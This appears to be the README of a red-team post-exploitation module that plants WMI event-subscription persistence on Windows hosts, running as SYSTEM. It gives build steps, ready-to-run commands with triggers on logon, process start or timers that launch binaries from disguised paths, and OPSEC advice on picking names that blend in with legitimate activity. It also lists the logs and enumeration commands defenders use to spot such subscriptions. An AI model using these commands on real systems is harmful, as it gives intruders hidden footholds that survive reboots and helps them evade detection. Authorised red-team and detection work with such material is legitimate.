# persistence-wmi

WMI Event Subscription Persistence BOF (MITRE ATT&CK T1546.003).

Creates or removes a permanent WMI event subscription that executes a
command when a WQL trigger condition is met.  Subscriptions survive
reboots and run as SYSTEM.

## Build

Requires `x86_64-w64-mingw32-gcc`.

```bash
make
```

Produces `wmi_persist.o`.

## Usage

```text
inline-execute /path/to/wmi_persist.o [action] [name] [wql_query] [command]
```

| Argument | Type | Description |
|---|---|---|
| `action` | int | `0` = create, `1` = remove |
| `name` | wide string | Subscription name (used for filter, consumer, and binding) |
| `wql_query` | wide string | WQL trigger query (create only) |
| `command` | wide string | Command line to execute (create only) |

### Examples

Create a subscription that fires every 60 seconds:

```text
inline-execute /path/to/wmi_persist.o 0 SystemCoreUpdate "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'" "C:\Windows\Tasks\svc.exe"
```

Create a subscription that fires on user logon:

```text
inline-execute /path/to/wmi_persist.o 0 LogonHelper "SELECT * FROM __InstanceCreationEvent WITHIN 15 WHERE TargetInstance ISA 'Win32_LogonSession' AND TargetInstance.LogonType = 2" "C:\ProgramData\update.exe"
```

Create a subscription that fires on specific process start:

```text
inline-execute /path/to/wmi_persist.o 0 ProcMon "SELECT * FROM __InstanceCreationEvent WITHIN 10 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'explorer.exe'" "C:\ProgramData\helper.exe"
```

Remove a subscription:

```text
inline-execute /path/to/wmi_persist.o 1 SystemCoreUpdate
```

## Common Trigger Queries

| Trigger | WQL Query |
|---|---|
| Polling interval (60s) | `SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'` |
| User logon | `SELECT * FROM __InstanceCreationEvent WITHIN 15 WHERE TargetInstance ISA 'Win32_LogonSession' AND TargetInstance.LogonType = 2` |
| Process start | `SELECT * FROM __InstanceCreationEvent WITHIN 10 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'notepad.exe'` |
| Time of day (8 AM) | `SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Hour = 8 AND TargetInstance.Minute = 0` |
| USB insertion | `SELECT * FROM __InstanceCreationEvent WITHIN 10 WHERE TargetInstance ISA 'Win32_DiskDrive' AND TargetInstance.InterfaceType = 'USB'` |

## WMI Objects Created

The BOF creates three linked WMI objects in the `root\subscription` namespace:

1. `__EventFilter` -- defines the trigger condition (WQL query)
2. `CommandLineEventConsumer` -- defines the action (command to execute)
3. `__FilterToConsumerBinding` -- links the filter to the consumer

## OPSEC Notes

- WMI event subscriptions survive reboots and persist until explicitly removed
- Subscriptions execute as SYSTEM regardless of the creating user
- Activity is logged in `Microsoft-Windows-WMI-Activity/Operational` event log
- Event IDs 5857, 5858, 5859, 5860, 5861 track WMI provider and subscription activity
- The subscription name and command are stored in the WMI repository (`C:\Windows\System32\wbem\Repository`)
- Defenders can enumerate subscriptions with `Get-WMIObject -Namespace root\Subscription -Class __EventFilter`
- Choose inconspicuous subscription names that blend with legitimate WMI activity
- The `WITHIN` polling interval in the WQL query affects how quickly the trigger fires (lower = faster but more resource use)
- Requires administrator privileges to create subscriptions in `root\subscription`
